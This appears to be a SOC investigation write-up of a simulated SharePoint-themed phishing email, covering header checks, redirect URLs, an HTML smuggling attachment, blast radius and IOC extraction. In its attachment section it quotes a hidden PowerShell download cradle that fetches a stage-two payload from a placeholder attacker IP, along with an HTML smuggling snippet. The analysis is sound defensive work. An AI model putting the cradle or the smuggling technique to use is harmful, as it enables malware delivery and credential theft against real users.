---
title: "Phishing Email Forensics: From Headers to IOCs"
date: 2026-12-05
layout: post
platform: "Lab"
writeup_type: "seasonal"
series: "Investigation Walkthroughs"
event_day: "Case 5"
permalink: "/writeups/investigations/phishing-email-forensics-headers-to-iocs/"
tags:
  - phishing
  - email-analysis
  - ioc-extraction
  - soc
---

# Phishing Email Forensics: From Headers to IOCs

## Scenario

The SOC received three user reports of a suspicious email claiming to be a SharePoint document sharing notification. The email bypassed the secure email gateway and landed in inboxes. The task: analyze the email, determine if it is malicious, extract IOCs, and assess blast radius.

This walkthrough follows the methodology implemented in [phish-analyzer](https://github.com/rumaiiis/phish-analyzer) -- header inspection, URL unwrapping, attachment analysis, and structured IOC export.

## The Email

```text
From: SharePoint Online <noreply@sharepointonline-notification.example.test>
To: finance-team@corp.example.test
Subject: [Action Required] Q4 Budget Review - Shared Document
Date: Wed, 20 Nov 2026 08:15:33 +0000
```

At first glance, it looks like a standard SharePoint notification. The sender display name is "SharePoint Online" but the actual domain is not Microsoft's.

## Header Analysis

### Received Headers (bottom to top)

```text
Received: from mail-gw.corp.example.test (192.0.2.5)
  by mail-internal.corp.example.test with ESMTPS
  id abc123; Wed, 20 Nov 2026 08:15:41 +0000

Received: from mx-relay.example.test (198.51.100.22)
  by mail-gw.corp.example.test with ESMTPS
  id def456; Wed, 20 Nov 2026 08:15:39 +0000

Received: from vps-node.hostservice.test (203.0.113.91)
  by mx-relay.example.test with SMTP
  id ghi789; Wed, 20 Nov 2026 08:15:37 +0000
```

The originating server is `203.0.113.91` (vps-node.hostservice.test). This is the actual sending infrastructure -- a VPS, not Microsoft's mail servers. The email passed through two relays before reaching the corporate gateway.

Key observation: the final hop used plain SMTP (not ESMTPS). No TLS on the originating connection.

### SPF Check

```text
Received-SPF: softfail (mail-gw.corp.example.test: domain of
  noreply@sharepointonline-notification.example.test does not designate
  203.0.113.91 as permitted sender) client-ip=203.0.113.91;
```

SPF result: **softfail**. The sending domain `sharepointonline-notification.example.test` does not authorize `203.0.113.91`. A softfail is not a hard reject, so the gateway accepted it.

### DKIM Check

```text
DKIM-Signature: v=1; a=rsa-sha256;
  d=sharepointonline-notification.example.test;
  s=default; ...

Authentication-Results: mail-gw.corp.example.test;
  dkim=pass header.d=sharepointonline-notification.example.test;
  spf=softfail;
  dmarc=none;
```

DKIM passes -- but for the attacker's own domain. This is a common trick: the attacker controls the sending domain and signs the email properly. DKIM pass does not mean the email is legitimate. It means the domain owner sent it, and the domain owner is the attacker.

### DMARC Check

```text
dmarc=none
```

No DMARC policy published for the sender domain. Without DMARC, the gateway cannot enforce alignment between the From header domain and the SPF/DKIM domains. This is why the email was delivered despite the SPF softfail.

## URL Analysis

The email body contains a button labeled "Open Document":

```html
<a href="https://sharepointonline-notification.example.test/redirect?
  token=eyJhbGciOiJIUzI1NiJ9.eyJ0IjoiY3JlZC1oYXJ2ZXN0In0.fake_sig
  &dest=https%3A%2F%2Flogin.microsoftonline.example.test%2Fauth"
  style="background-color:#0078D4; color:white; padding:12px 24px;">
  Open Document
</a>
```

The URL structure:
1. First hop: `sharepointonline-notification.example.test/redirect` -- attacker's redirect service
2. Final destination: `login.microsoftonline.example.test/auth` -- credential harvesting page

The base64 JWT token decodes to `{"alg":"HS256"}{"t":"cred-harvest"}` -- the attacker tagged this link for campaign tracking.

### Safe Links Unwrapping

Some recipients had Microsoft Safe Links enabled, wrapping the URL:

```text
https://eur01.safelinks.protection.outlook.test/?url=https%3A%2F%2F
sharepointonline-notification.example.test%2Fredirect%3Ftoken%3D...
&data=05%7C02%7C&sdata=abc123&reserved=0
```

Unwrapping Safe Links to get the original URL is a standard step. The phish-analyzer tool handles this automatically for Safe Links, Proofpoint, and Mimecast URL rewriting.

### Landing Page

The credential harvesting page at `login.microsoftonline.example.test` mimicked the Microsoft Entra ID sign-in page. Key differences from the real page:

- Domain is not `login.microsoftonline.com`
- SSL certificate issued by Let's Encrypt for the fake domain
- Form action POSTs credentials to `203.0.113.91:8443/collect`

## Attachment Analysis

The email included an HTML attachment: `Q4-Budget-Review.html` (12,847 bytes).

```bash
sha256sum Q4-Budget-Review.html
# d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5

file Q4-Budget-Review.html
# HTML document, UTF-8 Unicode text
```

Opening the HTML in a sandbox browser revealed it was an HTML smuggling payload:

```javascript
// Decoded from base64 blob in the attachment
var blob = new Blob([decoded_bytes], {type: 'application/zip'});
var url = URL.createObjectURL(blob);
// Auto-downloads a ZIP file containing a .lnk shortcut
```

The attachment smuggles a ZIP file through the browser. The ZIP contains:

```text
Q4-Budget-Review.zip
  └── Q4 Budget Review.pdf.lnk
        Target: powershell.exe -w hidden -ep bypass -c "IEX(IWR
          'https://203.0.113.91:8443/stage2' -UseBasicParsing)"
```

A .lnk file masquerading as a PDF. Double-clicking would execute a PowerShell download cradle.

## Blast Radius Assessment

```bash
# Search mail logs for the sender domain
grep "sharepointonline-notification.example.test" /var/log/mail/delivery.log
```

```text
2026-11-20 08:15:39 -> finance-team@corp.example.test  DELIVERED
2026-11-20 08:15:40 -> hr-managers@corp.example.test    DELIVERED
2026-11-20 08:15:40 -> exec-assistants@corp.example.test DELIVERED
2026-11-20 08:16:02 -> it-helpdesk@corp.example.test    QUARANTINED
```

Three distribution lists received the email (delivered). One was quarantined by a secondary filter. Expanding the distribution lists:

- finance-team: 12 recipients
- hr-managers: 5 recipients
- exec-assistants: 4 recipients

Total: **21 delivered, 1 quarantined**.

Checking proxy logs for anyone who clicked the URL:

```text
2026-11-20 08:22:14 192.0.2.87 GET sharepointonline-notification.example.test/redirect?token=...
2026-11-20 08:22:15 192.0.2.87 GET login.microsoftonline.example.test/auth
2026-11-20 08:34:51 192.0.2.92 GET sharepointonline-notification.example.test/redirect?token=...
```

Two users clicked. User at `192.0.2.87` reached the credential harvesting page. Password reset required.

## Extracted IOCs

```text
# Network
203.0.113.91              -- sending VPS and C2/collection server
sharepointonline-notification.example.test  -- phishing sender domain
login.microsoftonline.example.test          -- credential harvesting domain

# URLs
https://sharepointonline-notification.example.test/redirect?token=...
https://login.microsoftonline.example.test/auth
https://203.0.113.91:8443/collect
https://203.0.113.91:8443/stage2

# Email
noreply@sharepointonline-notification.example.test
Subject: "[Action Required] Q4 Budget Review - Shared Document"

# Files
Q4-Budget-Review.html
  SHA-256: d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5
Q4 Budget Review.pdf.lnk
  SHA-256: e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6
```

## Containment

1. Blocked sender domain and IPs at the email gateway
2. Purged delivered emails from all 21 mailboxes using compliance search
3. Added harvesting domain to web proxy blocklist
4. Forced password reset for two users who clicked
5. Revoked active sessions for the user who reached the harvesting page
6. Submitted HTML attachment and .lnk to sandbox for full detonation report
7. Exported IOCs as STIX 2.1 bundle for TI platform ingestion

## Lessons

- SPF softfail alone does not block delivery. Without DMARC enforcement on the recipient side, spoofed-looking domains with valid DKIM pass through.
- DKIM pass on a phishing email means the attacker controls the domain. It is not a trust signal.
- HTML smuggling bypasses attachment scanning because the malicious payload is assembled client-side in the browser.
- Distribution list targeting amplifies blast radius. 1 email became 22 deliveries.
- Two users clicked within 20 minutes. Automated URL analysis at gateway time would have flagged the redirect chain before any user interaction.
